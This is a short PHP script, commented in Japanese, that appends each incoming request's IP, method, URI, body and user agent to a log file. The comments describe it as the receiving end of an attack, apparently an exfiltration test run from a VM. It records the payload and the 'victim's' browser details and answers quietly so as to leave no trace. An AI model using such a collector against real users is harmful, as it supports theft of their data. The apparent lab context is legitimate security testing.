<?php
// ログファイル名を指定
$log_file = 'log.txt'; // このファイルに追記します

// --------------------------------------------------
// 記録する情報
// --------------------------------------------------

// 日時
$entry = "[" . date('Y-m-d H:i:s') . "] \n";

// 1. リクエスト元IP (VMのIPのはず)
$entry .= "REMOTE_ADDR: " . ($_SERVER['REMOTE_ADDR'] ?? 'N/A') . "\n";

// 2. リクエストメソッド
$entry .= "METHOD: " . ($_SERVER['REQUEST_METHOD'] ?? 'N/A') . "\n";

// 3. リクエストURI (★ここにペイロードが記録される)
$entry .= "URI: " . ($_SERVER['REQUEST_URI'] ?? 'N/A') . "\n";

// 4. POSTデータ (今回はGETなのでN/Aのはず)
$post_data = file_get_contents('php://input');
$entry .= "POST_BODY: " . ($post_data ? $post_data : 'N/A') . "\n";

// 5. ユーザーエージェント (被害者のブラウザ情報)
$entry .= "USER_AGENT: " . ($_SERVER['HTTP_USER_AGENT'] ?? 'N/A') . "\n";

$entry .= "----------------------------------------\n\n";

// --------------------------------------------------
// ログファイルに追記
// --------------------------------------------------
file_put_contents($log_file, $entry, FILE_APPEND);

// 攻撃元（VM）には正常な応答を返し、痕跡を残さない
// (今回はデバッグのため、画面に何が記録されたか表示してもOK)
header('HTTP/1.1 200 OK');
echo "Log recorded.";
?>